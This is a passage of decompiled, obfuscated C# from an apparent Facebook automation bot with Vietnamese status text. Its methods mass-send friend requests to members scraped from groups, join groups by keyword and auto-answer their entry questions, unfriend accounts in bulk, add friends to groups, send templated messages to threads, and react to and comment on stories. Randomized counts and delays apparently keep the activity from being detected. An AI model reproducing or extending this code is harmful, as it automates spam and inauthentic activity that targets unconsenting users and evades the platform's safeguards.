								{
									return -1;
								}
								if (a00DA00E_0.method_28("[href=\"/\"]") || a00DA00E_0.method_94())
								{
									break;
								}
								for (int i = 0; i < 3; i++)
								{
									if (!a00DA00E_0.F51C9FAA("a[href*=\"/group/leave/\"]"))
									{
										a00DA00E_0.method_40(2.0);
										continue;
									}
									a00DA00E_0.method_40(3.0);
									break;
								}
								if (a00DA00E_0.method_28("[name=\"confirm\"]", 10.0))
								{
									num3 = 0;
									a00DA00E_0.method_41(2, 3);
									a00DA00E_0.F51C9FAA("[name=\"confirm\"]");
									a00DA00E_0.method_41(2, 3);
									flag2 = true;
								}
								else
								{
									num3++;
									if (num3 == 20)
									{
										break;
									}
								}
							}
							else
							{
								a00DA00E_0.method_14("https://mobile.facebook.com/groups/" + text + "/?notif_t=added_to_group_reminder");
								a00DA00E_0.method_40(1.0);
								string text3 = a00DA00E_0.method_13();
								if (a00DA00E_0.method_28("[data-ajaxify-href*=\"invite_response=decline\"]", 10.0))
								{
									a00DA00E_0.E4A9D981("[data-ajaxify-href*=\"invite_response=decline\"]");
									for (int j = 0; j < 20; j++)
									{
										if (a00DA00E_0.method_13() != text3)
										{
											break;
										}
										Thread.Sleep(1000);
									}
									flag2 = true;
								}
							}
						}
						else
						{
							flag2 = a00DA00E_0.B4B8AA87();
						}
						if (flag2)
						{
							num++;
							method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {CF276D91} ({num}/{num2})...");
							if (num >= num2)
							{
								break;
							}
							D6AECB1B(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {CF276D91} ({num}/{num2}), đợi {{time}}s...", BA30FE27, int_5);
						}
						goto IL_03ce;
					}
					break;
					IL_03ce:;
				}
			}
		}
		catch (Exception exception_)
		{
			GClass6.smethod_56(a00DA00E_0, exception_, "Error Leave Group");
		}
		if (flag)
		{
			a00DA00E_0.method_49();
		}
		return num;
	}

	private bool method_78(string string_2, List<string> list_5)
	{
		bool result = false;
		try
		{
			for (int i = 0; i < list_5.Count; i++)
			{
				if (GClass6.smethod_65(string_2).ToLower().Contains(GClass6.smethod_65(list_5[i]).ToLower()))
				{
					result = true;
					return result;
				}
			}
			return result;
		}
		catch
		{
			return result;
		}
	}

	private List<string> BEAE608D(A00DA00E C2990691, int int_3, bool bool_6, int F589D2A5, bool FA020136, List<string> A60D5698, bool B820DE29, List<string> A5AABEB4)
	{
		List<string> list = new List<string>();
		try
		{
			if (int_3 == 2)
			{
				A60D5698 = A60D5698.ConvertAll((string string_0) => string_0.ToLower());
			}
			List<string> list2 = C2990691.B79CE921(int_3 == 1);
			for (int i = 0; i < list2.Count; i++)
			{
				string text = list2[i].Split('|')[0];
				switch (int_3)
				{
				case 0:
					list.Add(text);
					continue;
				case 1:
				{
					string text2 = list2[i].Split('|')[3];
					if (text2.ToString().ToLower() == "true")
					{
						list.Add(text);
					}
					continue;
				}
				}
				string string_ = list2[i].Split('|')[1];
				string value = list2[i].Split('|')[2];
				if ((bool_6 && Convert.ToInt32(value) < F589D2A5) || (FA020136 && method_78(string_, A60D5698)) || (B820DE29 && method_78(text, A5AABEB4)))
				{
					list.Add(text);
				}
			}
		}
		catch
		{
		}
		return list;
	}

	public int FF07E0B4(int FC30D90B, string string_2, A00DA00E B580AFBF, GClass8 gclass8_0, string string_3 = "")
	{
		int bA38C = gclass8_0.method_4("nudSoLuongFrom");
		int f6183B = gclass8_0.method_4("nudSoLuongTo");
		int fCAC748E = gclass8_0.method_4("nudDelayFrom");
		int e29F = gclass8_0.method_4("nudDelayTo");
		List<string> list = gclass8_0.method_3("txtUid");
		bool flag = gclass8_0.method_5("ckbChiKetBanTenCoDau");
		int num = gclass8_0.method_4("cbbFacebookWeb", 3);
		int num2 = 0;
		int num3 = 0;
		int num4 = 0;
		try
		{
			int num5 = B580AFBF.D9AD2D17(bA38C, f6183B);
			num4 = ((num5 >= 100) ? 10 : 5);
			string text = "";
			switch (num)
			{
			case 2:
				while (list.Count > 0)
				{
					text = list[E638E032.random_0.Next(0, list.Count)];
					list.Remove(text);
					int num9;
					do
					{
						B580AFBF.method_14("https://m.facebook.com/browse/group/members/?id=" + text + "&start=0&listType=list_nonfriend_nonadmin");
						B580AFBF.method_40(2.0);
						num9 = B580AFBF.method_122();
					}
					while (num9 == 1);
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num9))
					{
						string text8 = "[data-sigil=\"m-add-friend-flyout\"]:not([style*=\"display: none\"])";
						method_123(FC30D90B, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num2 + 1}/{num5})...");
						while (true)
						{
							if (!B580AFBF.method_28(text8))
							{
								for (int i = 1; i < 5; i++)
								{
									B580AFBF.E49C4AB9(0, i * 1000);
									B580AFBF.method_40(2.0);
									if (B580AFBF.method_28(text8))
									{
										break;
									}
								}
								if (!B580AFBF.method_28(text8))
								{
									break;
								}
							}
							if (!B580AFBF.method_115())
							{
								num3 = 0;
								goto IL_0196;
							}
							num3++;
							if (num3 < num4)
							{
								B580AFBF.E081CF9A(text8);
								goto IL_0196;
							}
							goto end_IL_006e;
							IL_0196:
							bool flag2 = true;
							if (flag)
							{
								string text9 = B580AFBF.method_16("return document.querySelector('[id^=\"member_\"]:has(" + text8 + ") h3').innerText").ToString();
								if (!GClass6.smethod_63(text9))
								{
									flag2 = false;
								}
							}
							if (!flag2 || !B580AFBF.method_19(text8))
							{
								continue;
							}
							num2++;
							D6AECB1B(FC30D90B, string_2 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_3, num2, num5, GClass18.EB2AF72C("đợi")), fCAC748E, e29F);
							if (num2 < num5)
							{
								method_123(FC30D90B, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num2 + 1}/{num5})...");
								continue;
							}
							goto end_IL_006e;
						}
						continue;
					}
					return -1;
				}
				break;
			case 1:
				B580AFBF.B33FF529();
				while (list.Count > 0)
				{
					text = list[E638E032.random_0.Next(0, list.Count)];
					list.Remove(text);
					Queue<string> queue = new Queue<string>();
					queue.Enqueue("https://www.facebook.com/groups/" + text + "/members/things_in_common");
					queue.Enqueue("https://www.facebook.com/groups/" + text + "/members/near_you");
					queue.Enqueue("https://www.facebook.com/groups/" + text + "/members");
					string text2 = queue.Dequeue();
					int num6;
					do
					{
						B580AFBF.method_14(text2);
						B580AFBF.method_40(2.0);
						num6 = B580AFBF.method_122();
					}
					while (num6 == 1);
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num6))
					{
						string text3 = string_2 + GClass18.EB2AF72C("Đang") + " " + string_3 + " ";
						int tickCount = Environment.TickCount;
						int num7 = 300;
						int num8 = 0;
						num3 = 0;
						method_123(FC30D90B, text3 + $"({num2 + 1}/{num5})...");
						while (Environment.TickCount - tickCount <= num7 * 1000 && !E638E032.smethod_3() && !B580AFBF.method_3())
						{
							if (!B580AFBF.method_13().Contains(text2))
							{
								B580AFBF.method_14(text2);
								num8 = 0;
							}
							if (!B580AFBF.method_115())
							{
								goto IL_04cb;
							}
							num3++;
							if (num3 < num4)
							{
								goto IL_04cb;
							}
							goto end_IL_006e;
							IL_04cb:
							num8++;
							string text4 = "//div[@role=\"list\"]//div[@data-visualcompletion and @role=\"listitem\" and not(descendant::span[not(@id) and (descendant::text()=\"Admin\" or descendant::text()=\"Moderator\")]) ]";
							if (num8 > B580AFBF.F9AC8B01(text4))
							{
								B580AFBF.method_30("(" + text4 + ")[last()]");
								B580AFBF.method_40(5.0);
								if (num8 > B580AFBF.F9AC8B01(text4))
								{
									if (queue.Count <= 0)
									{
										break;
									}
									text2 = queue.Dequeue();
									B580AFBF.method_14(text2);
									num8 = 0;
									continue;
								}
							}
							string text5 = $"({text4})[{num8}]";
							string text6 = text5 + "//div[not(@aria-disabled=\"true\") and @aria-label=\"Add friend\"]";
							if (!B580AFBF.method_28(text6))
							{
								continue;
							}
							if (flag)
							{
								string text7 = B580AFBF.B2906888(text5 + "//span[@id]");
								if (!GClass6.smethod_63(text7))
								{
									continue;
								}
							}
							if (!B580AFBF.method_19(text6))
							{
								continue;
							}
							num2++;
							D6AECB1B(FC30D90B, text3 + $"({num2}/{num5}), đợi {{time}}s...", fCAC748E, e29F);
							if (num2 < num5)
							{
								method_123(FC30D90B, text3 + $"({num2 + 1}/{num5})...");
								tickCount = Environment.TickCount;
								continue;
							}
							goto end_IL_006e;
						}
						continue;
					}
					return -1;
				}
				break;
			}
			end_IL_006e:;
		}
		catch
		{
		}
		return num2;
	}

	public int BE8E6DA5(int int_3, string F9B9D50C, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_2 = "")
	{
		int bA38C = gclass8_0.method_4("nudSoLuongFrom");
		int f6183B = gclass8_0.method_4("nudSoLuongTo");
		int bA38C2 = gclass8_0.method_4("nudDelayFrom");
		int f6183B2 = gclass8_0.method_4("nudDelayTo");
		List<string> list = gclass8_0.method_3("txtTuKhoa");
		bool flag = gclass8_0.method_5("ckbTuDongTraLoiCauHoi");
		List<string> list2 = gclass8_0.method_3("txtCauTraLoi");
		List<string> list3 = new List<string>();
		if (gclass8_0.method_5("ckbGroupId"))
		{
			list3 = gclass8_0.method_3("txtGroupId");
		}
		int result = 0;
		bool flag2 = false;
		try
		{
			int num = a00DA00E_0.D9AD2D17(bA38C, f6183B);
			string text = list.smethod_7();
			text = GClass6.C61F4EB9(text);
			int num2 = 0;
			while (true)
			{
				IL_0356:
				if (!flag2)
				{
					a00DA00E_0.method_14("https://mbasic.facebook.com/search/groups/?q=" + text.B7ADB703() + "&source=filter&isTrending=0&paipv=0");
				}
				else
				{
					a00DA00E_0.method_14("https://www.facebook.com/search/groups/?q=" + text.B7ADB703());
				}
				a00DA00E_0.method_40(2.0);
				int num3 = a00DA00E_0.method_122();
				if (num3 == 1)
				{
					continue;
				}
				if (!new List<int> { -3, -2, -1, 2 }.Contains(num3))
				{
					int num4 = a00DA00E_0.C3250D05();
					if (num4 == 1)
					{
						if (!flag2)
						{
							flag2 = true;
							a00DA00E_0.method_48();
							if (a00DA00E_0.B33FF529() == 1)
							{
								continue;
							}
						}
						a00DA00E_0.method_54();
					}
					if (num4 == 1)
					{
						int tickCount = Environment.TickCount;
						int num5 = 60;
						while (!E638E032.smethod_3() && Environment.TickCount - tickCount <= num5 * 1000 && !a00DA00E_0.method_3())
						{
							string text2 = a00DA00E_0.D817272A(0.0, new List<string> { "[aria-label^=\"Join \"]" });
							string text3 = text2;
							string text4 = text3;
							if (!(text4 == "[aria-label^=\"Join \"]"))
							{
								num3 = a00DA00E_0.method_122();
								if (num3 == 1)
								{
									goto IL_0356;
								}
								if (new List<int> { -3, -2, -1, 2 }.Contains(num3))
								{
									return -1;
								}
							}
							else
							{
								if (a00DA00E_0.method_94())
								{
									break;
								}
								if (a00DA00E_0.method_28("[role=\"dialog\"][aria-label$=\" questions\"]"))
								{
									string text5 = "[role=\"dialog\"][aria-label$=\" questions\"]";
									if (flag && list2.Count > 0)
									{
										a00DA00E_0.A8BCD80C(list2);
									}
									else
									{
										a00DA00E_0.method_19(text5 + " [aria-label=\"Close\"]");
									}
								}
								else if (a00DA00E_0.method_28("[aria-label=\"Exit without answering?\"][role=\"dialog\"] [aria-label=\"Exit\"]"))
								{
									a00DA00E_0.method_19("[aria-label=\"Exit without answering?\"][role=\"dialog\"] [aria-label=\"Exit\"]");
								}
								else
								{
									a00DA00E_0.method_19(text2);
									num2++;
									method_123(int_3, F9B9D50C + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_2, num2, num, GClass18.EB2AF72C("đợi")), a00DA00E_0.D9AD2D17(bA38C2, f6183B2));
									if (num2 >= num)
									{
										break;
									}
									tickCount = Environment.TickCount;
								}
							}
							a00DA00E_0.method_40(2.0);
						}
						break;
					}
					while (true)
					{
						string string_3 = a00DA00E_0.method_13();
						bool flag3 = false;
						int num6 = a00DA00E_0.F9AC8B01("[href*=\"/a/group/join/\"]");
						for (int i = 0; i < num6; i++)
						{
							string value = Regex.Match(a00DA00E_0.method_9("[href*=\"/a/group/join/\"]|" + i, "href"), "group_id=(\\d+)&").Groups[1].Value;
							if (list3.Count <= 0 || list3.Contains(value))
							{
								a00DA00E_0.F51C9FAA("[href*=\"/a/group/join/\"]|" + i);
								a00DA00E_0.method_40(2.0);
								flag3 = true;
								break;
							}
						}
						if (flag3)
						{
							if (a00DA00E_0.method_5().Contains("group-membership-criteria-answer-form") && flag)
							{
								GClass7.smethod_0(a00DA00E_0, list2);
								if (a00DA00E_0.F51C9FAA("#group-membership-criteria-answer-form [type=\"submit\"]"))
								{
									a00DA00E_0.method_41(2, 3);
								}
							}
							if (a00DA00E_0.method_94())
							{
								break;
							}
							num2++;
							if (num2 >= num)
							{
								break;
							}
							method_123(int_3, F9B9D50C + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_2, num2, num, GClass18.EB2AF72C("đợi")), a00DA00E_0.D9AD2D17(bA38C2, f6183B2));
							a00DA00E_0.method_14(string_3);
						}
						else
						{
							if (!a00DA00E_0.method_28("#see_more_pager a"))
							{
								break;
							}
							a00DA00E_0.DC108C3D("#see_more_pager a");
							a00DA00E_0.method_40(1.0);
							a00DA00E_0.F51C9FAA("#see_more_pager a");
						}
						a00DA00E_0.method_40(2.0);
						num3 = a00DA00E_0.method_122();
						if (new List<int> { -3, -2, -1, 1, 2 }.Contains(num3))
						{
							return -1;
						}
					}
					break;
				}
				return -1;
			}
		}
		catch
		{
		}
		if (flag2)
		{
			a00DA00E_0.method_49();
		}
		return result;
	}

	public int method_79(int int_3, string string_2, A00DA00E E3B303B2, GClass8 D381C583, string F802E521 = "")
	{
		int num = D381C583.method_4("cbbTypeHuyKetBan");
		int bA38C = D381C583.method_4("nudSoLuongFrom");
		int f6183B = D381C583.method_4("nudSoLuongTo");
		int fCAC748E = D381C583.method_4("nudDelayFrom");
		int e29F = D381C583.method_4("nudDelayTo");
		List<string> second = D381C583.method_3("txtUidHuyKetBan");
		List<string> list = D381C583.method_3("txtUidKhongHuyKetBan");
		int num2 = 0;
		int num3 = E3B303B2.D9AD2D17(bA38C, f6183B);
		if (num3 <= 0)
		{
			return num2;
		}
		List<string> list2 = E3B303B2.method_52((num == 1) ? 2 : 0);
		if (num == 2)
		{
			list2 = list2.Intersect(second).ToList();
		}
		if (list.Count > 0)
		{
			list2 = list2.Except(list).ToList();
		}
		if (list2.Count == 0)
		{
			return num2;
		}
		string text = "";
		bool flag = false;
		try
		{
			if (list2.Count < num3)
			{
				num3 = list2.Count;
			}
			while (list2.Count > 0)
			{
				method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {F802E521} ({num2 + 1}/{num3})...");
				text = list2[E638E032.random_0.Next(0, list2.Count)];
				list2.Remove(text);
				int num5;
				while (true)
				{
					if (!flag)
					{
						E3B303B2.method_14("https://m.facebook.com/removefriend.php?friend_id=" + text + "&unref=bd_profile_button");
					}
					else
					{
						E3B303B2.method_14("https://facebook.com/" + text);
					}
					E3B303B2.method_40(2.0);
					int num4 = E3B303B2.method_122();
					if (num4 != 1)
					{
						if (new List<int> { -3, -2, -1, 2 }.Contains(num4))
						{
							return -1;
						}
						num5 = E3B303B2.C3250D05();
						if (num5 != 1)
						{
							break;
						}
						if (flag)
						{
							E3B303B2.method_54();
							break;
						}
						flag = true;
						E3B303B2.method_48();
						E3B303B2.B33FF529();
					}
				}
				bool flag2 = false;
				if (num5 == 1)
				{
					flag2 = E3B303B2.method_103();
				}
				else if (E3B303B2.method_28("[name=\"confirm\"]", 10.0))
				{
					E3B303B2.method_41(2, 3);
					E3B303B2.F51C9FAA("[name=\"confirm\"]");
					flag2 = true;
				}
				if (flag2)
				{
					num2++;
					method_123(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {F802E521} ({num2}/{num3})...");
					if (num2 >= num3)
					{
						break;
					}
					D6AECB1B(int_3, string_2 + GClass18.EB2AF72C("Đang") + $" {F802E521} ({num2}/{num3}), đợi {{time}}s...", fCAC748E, e29F);
				}
			}
		}
		catch
		{
		}
		if (flag)
		{
			E3B303B2.method_49();
		}
		return num2;
	}

	public int A0B6040B(int E40BFE83, string string_2, A00DA00E FE129625, int int_3, int int_4, int int_5, int DA2811B4, string string_3 = "")
	{
		int num = 0;
		int num2 = FE129625.D9AD2D17(int_3, int_4);
		int num3 = 0;
		int num4 = 0;
		try
		{
			int num5;
			do
			{
				FE129625.method_14("https://m.facebook.com/friends/center/requests/outgoing/");
				FE129625.method_41(2, 3);
				num5 = FE129625.method_122();
			}
			while (num5 == 1);
			if (new List<int> { -3, -2, -1, 2 }.Contains(num5))
			{
				return -1;
			}
			if (FE129625.method_28("[data-sigil=\"context-layer-root content-pane\"]", 10.0))
			{
				if (Convert.ToInt32(FE129625.method_16("return document.querySelectorAll('[data-sigil=\"undoable-action\"]').length").ToString()) == 0)
				{
					return num;
				}
				while (num < num2)
				{
					if (!FE129625.method_3())
					{
						if (FE129625.method_16("return document.querySelectorAll('[data-sigil=\"undoable-action\"]')[" + num4 + "].getAttribute('data-sigil')").ToString() != "")
						{
							FE129625.method_41(2, 3);
							FE129625.method_19("[data-sigil=\"touchable check m-cancel-request\"]|" + num4);
							num++;
							num4++;
							method_123(E40BFE83, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num}/{num2})...");
							FE129625.method_40(E638E032.random_0.Next(int_5, DA2811B4 + 1));
							continue;
						}
						break;
					}
					return -2;
				}
			}
		}
		catch
		{
		}
		return num;
	}

	public int method_80(int A812612F, string string_2, A00DA00E a00DA00E_0, GClass8 D62FECA8, string string_3 = "")
	{
		int bA38C = D62FECA8.method_4("nudSoLuongFrom");
		int f6183B = D62FECA8.method_4("nudSoLuongTo");
		int minValue = D62FECA8.method_4("nudDelayFrom");
		int num = D62FECA8.method_4("nudDelayTo");
		List<string> list = D62FECA8.method_3("txtUid");
		int num2 = D62FECA8.method_4("typeInvite");
		int num3 = 0;
		bool flag = false;
		try
		{
			List<string> list2 = new List<string>();
			if (num2 == 0)
			{
				list2 = a00DA00E_0.method_116();
			}
			int num4 = 0;
			while (num4 < list.Count)
			{
				method_123(A812612F, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num4 + 1}/{list.Count})...");
				int num5 = a00DA00E_0.D9AD2D17(bA38C, f6183B);
				while (true)
				{
					IL_03bc:
					if (!flag)
					{
						a00DA00E_0.method_14("https://m.facebook.com/groups/members/search/?group_id=" + list[num4]);
					}
					else
					{
						a00DA00E_0.method_14("https://facebook.com/groups/" + list[num4]);
					}
					int num6 = a00DA00E_0.method_122();
					if (num6 == 1)
					{
						continue;
					}
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num6))
					{
						int num7 = a00DA00E_0.C3250D05();
						if (num7 != 2)
						{
							if (!flag)
							{
								flag = true;
								a00DA00E_0.method_48();
								a00DA00E_0.B33FF529();
								continue;
							}
							a00DA00E_0.method_54();
						}
						if (num7 == 2)
						{
							if (num2 == 0)
							{
								List<string> list3 = EAB8FD20(list2);
								string text = "";
								int num8 = 0;
								int num9 = 0;
								if (a00DA00E_0.method_28("[data-sigil=\" tokenizer-input focus-receiver\"]", 5.0))
								{
									while (list3.Count > 0)
									{
										num6 = a00DA00E_0.method_122();
										if (num6 != 1)
										{
											if (!new List<int> { -3, -2, -1, 2 }.Contains(num6))
											{
												text = list3[E638E032.random_0.Next(0, list3.Count)];
												list3.Remove(text);
												num8 = Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('[data-sigil=\"tokenizer-input-container\"]>div>span').length").ToString());
												a00DA00E_0.D4AB1315("[data-sigil=\" tokenizer-input focus-receiver\"]", text);
												a00DA00E_0.method_40(0.5);
												a00DA00E_0.method_23("[data-sigil=\" tokenizer-input focus-receiver\"]");
												num9 = Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('[data-sigil=\"tokenizer-input-container\"]>div>span').length").ToString());
												if (num8 == num9)
												{
													a00DA00E_0.B6806203("[data-sigil=\" tokenizer-input focus-receiver\"]");
												}
												if (num9 == num5)
												{
													break;
												}
												continue;
											}
											return -1;
										}
										goto IL_03bc;
									}
									a00DA00E_0.F51C9FAA("[data-testid=\"addSelectedButton\"]");
									a00DA00E_0.method_41(3, 4);
									if (a00DA00E_0.method_28("#addMembersInfoArea>span", 5.0))
									{
										num3 += Convert.ToInt32(Regex.Match(a00DA00E_0.method_16("return document.querySelector('#addMembersInfoArea>span').innerText").ToString(), "(.*?) ").Groups[1].Value);
									}
								}
							}
							else
							{
								int num10 = 0;
								int num11 = 0;
								while (true)
								{
									if (a00DA00E_0.method_28("[data-sigil=\"touchable efs-item\"]", 10.0))
									{
										num10 = a00DA00E_0.F9AC8B01("[data-sigil=\"touchable efs-item\"]");
										if (num3 >= num5)
										{
											break;
										}
										num6 = a00DA00E_0.method_122();
										if (num6 != 1)
										{
											if (!new List<int> { -3, -2, -1, 2 }.Contains(num6))
											{
												int num12 = 0;
												while (true)
												{
													if (num12 >= num10)
													{
														a00DA00E_0.F49F5326();
														break;
													}
													a00DA00E_0.F51C9FAA("[data-sigil=\"touchable efs-item\"]|" + 0);
													num3++;
													if (num3 < num5)
													{
														a00DA00E_0.method_40(E638E032.random_0.Next(minValue, num + 1));
														num12++;
														continue;
													}
													goto end_IL_005c;
												}
												continue;
											}
											return -1;
										}
										goto IL_03bc;
									}
									num11++;
									if (num11 != 1)
									{
										a00DA00E_0.F49F5326();
										continue;
									}
									goto end_IL_005c;
								}
							}
						}
						else
						{
							a00DA00E_0.method_113(num5, num2, list2);
							a00DA00E_0.method_40(E638E032.random_0.Next(minValue, num + 1));
						}
						num4++;
						break;
					}
					return -1;
				}
			}
			end_IL_005c:;
		}
		catch
		{
		}
		if (flag)
		{
			a00DA00E_0.method_49();
		}
		return num3;
	}

	public int AB061B2C(int EC05B18F, string string_2, A00DA00E a00DA00E_0, int E5AB088A, int int_3, int F1A5909E, int B70E4D18, List<string> C28F1B2D, string string_3 = "")
	{
		int num = 0;
		int num2 = a00DA00E_0.D9AD2D17(E5AB088A, int_3);
		int num3 = 0;
		string text = "";
		List<string> list = EAB8FD20(C28F1B2D);
		try
		{
			while (true)
			{
				IL_0295:
				if (GClass7.B3B17D37(a00DA00E_0) != -2)
				{
					int num4 = a00DA00E_0.method_122();
					if (num4 == 1)
					{
						continue;
					}
					if (!new List<int> { -3, -2, -1, 2 }.Contains(num4))
					{
						int num5 = 0;
						while (true)
						{
							if (num5 < 5 && a00DA00E_0.method_28("#see_older_threads", 3.0))
							{
								num3 = Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('#threadlist_rows a').length").ToString()) - 1;
								if (num3 >= num2)
								{
									break;
								}
								a00DA00E_0.F51C9FAA("#see_older_threads");
								a00DA00E_0.method_41(2, 3);
								num5++;
								continue;
							}
							num3 = Convert.ToInt32(a00DA00E_0.method_16("return document.querySelectorAll('#threadlist_rows a').length").ToString());
							if (num3 != 0)
							{
								break;
							}
							return num;
						}
						int num6 = 0;
						while (num6 < num3 && num < num2)
						{
							num4 = a00DA00E_0.method_122();
							if (num4 != 1)
							{
								if (!new List<int> { -3, -2, -1, 2 }.Contains(num4))
								{
									a00DA00E_0.F51C9FAA("#threadlist_rows a|" + num6);
									a00DA00E_0.method_41(2, 3);
									if (a00DA00E_0.method_28("[data-sigil=\"m-textarea-input photo-textarea\"]", 10.0))
									{
										if (list.Count == 0)
										{
											list = EAB8FD20(C28F1B2D);
										}
										text = list[E638E032.random_0.Next(0, list.Count)];
										list.Remove(text);
										text = GClass6.C61F4EB9(text);
										string newValue = a00DA00E_0.method_16("return document.title.split('-')[0]").ToString();
										text = text.Replace("[u]", newValue);
										a00DA00E_0.D4AB1315("[data-sigil=\"m-textarea-input photo-textarea\"]", text + " ");
										a00DA00E_0.method_41(2, 3);
										if (a00DA00E_0.method_28("[name=\"Send\"],[name=\"send\"]", 5.0))
										{
											a00DA00E_0.F51C9FAA("[name=\"Send\"],[name=\"send\"]");
										}
										if (!a00DA00E_0.method_28("[data-sigil=\"context-layer-root content-pane\"]>div>span>div", 5.0))
										{
											num++;
										}
										method_123(EC05B18F, string_2 + GClass18.EB2AF72C("Đang") + $" {string_3} ({num}/{num2})...");
										a00DA00E_0.method_40(E638E032.random_0.Next(F1A5909E, B70E4D18 + 1));
										if (GClass7.B3B17D37(a00DA00E_0) == -2)
										{
											return -2;
										}
									}
									num6++;
									continue;
								}
								return -1;
							}
							goto IL_0295;
						}
						break;
					}
					return -1;
				}
				return -2;
			}
		}
		catch
		{
		}
		return num;
	}

	public int method_81(int B19A2D37, string C11B8B38, A00DA00E ACACEF9A, GClass8 gclass8_0, string string_2 = "")
	{
		string text = "https://www.facebook.com/watch/?locale=en_US";
		gclass8_0.method_6("link", text);
		return F92891B7(B19A2D37, C11B8B38, ACACEF9A, gclass8_0, string_2);
	}

	public int B89BA18E(int CC8849B2, string C69B3A22, A00DA00E B7BF7E0D, GClass8 F41A82BF, string string_2 = "")
	{
		int bA38C = F41A82BF.method_4("nudSoLuongFrom");
		int f6183B = F41A82BF.method_4("nudSoLuongTo");
		int fCAC748E = F41A82BF.method_4("nudDelayFrom");
		int e29F = F41A82BF.method_4("nudDelayTo");
		int num = 0;
		B7BF7E0D.method_48();
		try
		{
			int num2 = B7BF7E0D.D9AD2D17(bA38C, f6183B);
			int num3;
			do
			{
				B7BF7E0D.method_14("https://www.facebook.com/notifications/?locale=en_US");
				B7BF7E0D.method_40(2.0);
				num3 = B7BF7E0D.method_122();
			}
			while (num3 == 1);
			if (new List<int> { -3, -2, -1, 2 }.Contains(num3))
			{
				return -1;
			}
			int tickCount = Environment.TickCount;
			int num4 = 60;
			while (!E638E032.smethod_3() && Environment.TickCount - tickCount <= num4 * 1000 && !B7BF7E0D.method_3())
			{
				int num5 = B7BF7E0D.F9AC8B01("div[role=\"none\"]:has(a)");
				if (num5 == 0)
				{
					break;
				}
				if (num >= num5)
				{
					if (B7BF7E0D.method_28("[aria-label=\"See previous notifications\"]"))
					{
						B7BF7E0D.method_19("[aria-label=\"See previous notifications\"]");
						B7BF7E0D.method_40(2.0);
						continue;
					}
					break;
				}
				B7BF7E0D.method_19($"div[role=\"none\"]:has(a)|{num}");
				B7BF7E0D.method_40(2.0);
				num++;
				B7BF7E0D.F13AE93C(B7BF7E0D.D9AD2D17(700, 1500));
				D6AECB1B(CC8849B2, C69B3A22 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num}/{num2}) {{time}}s...", fCAC748E, e29F);
				B7BF7E0D.F13AE93C(B7BF7E0D.D9AD2D17(-1200, -600));
				if (num < num2)
				{
					B7BF7E0D.method_15();
					tickCount = Environment.TickCount;
					continue;
				}
				break;
			}
		}
		catch
		{
		}
		B7BF7E0D.method_49();
		return num;
	}

	public int method_82(int ADAF30A3, string D995A892, A00DA00E a00DA00E_0, GClass8 B434582D, string B8BFCBBD = "")
	{
		a00DA00E_0.method_48(B434582D.method_4("nudWidthChrome", 500), B434582D.method_4("nudHeighChrome", 700));
		try
		{
			string e3B29C = B434582D.method_1("cbbScripts");
			int d427A6BE = B434582D.method_4("nudScriptTimeout");
			B434582D.method_8("cbbScripts");
			B434582D.method_8("nudScriptTimeout");
			a00DA00E_0.method_142(e3B29C, B434582D.method_10(), d427A6BE);
		}
		catch (Exception)
		{
		}
		a00DA00E_0.method_49();
		return 1;
	}

	public int AB075890(int int_3, string C5A4EA9F, A00DA00E BF076D91, GClass8 gclass8_0, string string_2 = "")
	{
		int bA38C = gclass8_0.method_4("nudSoLuongFrom");
		int f6183B = gclass8_0.method_4("nudSoLuongTo");
		int fCAC748E = gclass8_0.method_4("nudDelayFrom");
		int e29F = gclass8_0.method_4("nudDelayTo");
		bool flag = gclass8_0.method_5("ckbInteract");
		string text = gclass8_0.method_1("typeReaction");
		bool flag2 = gclass8_0.method_5("ckbComment");
		List<string> list = gclass8_0.method_3("txtComment");
		int num = 0;
		BF076D91.method_48();
		try
		{
			int num2 = BF076D91.D9AD2D17(bA38C, f6183B);
			int num3;
			do
			{
				BF076D91.method_14("https://www.facebook.com/stories/?locale=en_US");
				BF076D91.method_40(2.0);
				num3 = BF076D91.method_122();
			}
			while (num3 == 1);
			if (new List<int> { -3, -2, -1, 2 }.Contains(num3))
			{
				return -1;
			}
			int tickCount = Environment.TickCount;
			int num4 = 60;
			while (!E638E032.smethod_3() && Environment.TickCount - tickCount <= num4 * 1000 && !BF076D91.method_3())
			{
				if (!BF076D91.method_28("[aria-label^=\"Next \"]"))
				{
					if (BF076D91.method_28("[id][role]"))
					{
						BF076D91.F51C9FAA("[id][role]");
						BF076D91.method_40(2.0);
						continue;
					}
					break;
				}
				method_123(int_3, C5A4EA9F + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}/{num2})...");
				BF076D91.method_40(3.0);
				BF076D91.F51C9FAA("[aria-label=\"Pause\"]");
				if (flag && BF076D91.method_28("[role=\"toolbar\"]"))
				{
					string text2 = text.Split('|').ToList().smethod_7();
					BF076D91.F51C9FAA("[role=\"toolbar\"] [aria-label=\"" + text2 + "\"]");
					BF076D91.method_40(1.0);
				}
				if (flag2 && BF076D91.method_28("[role=\"textbox\"]") && list.Count > 0)
				{
					BF076D91.F51C9FAA("[role=\"textbox\"]");
					BF076D91.method_40(1.0);
					string f7BF148B = list.smethod_7();
					BF076D91.D4AB1315("[role=\"textbox\"]", f7BF148B);
					BF076D91.method_40(1.0);
					BF076D91.method_23("[role=\"textbox\"]");
					BF076D91.method_40(2.0);
				}
				num++;
				D6AECB1B(int_3, C5A4EA9F + GClass18.EB2AF72C("Đang") + $" {string_2} ({num}/{num2}), delay {{time}}s...", fCAC748E, e29F);
				if (num < num2)
				{
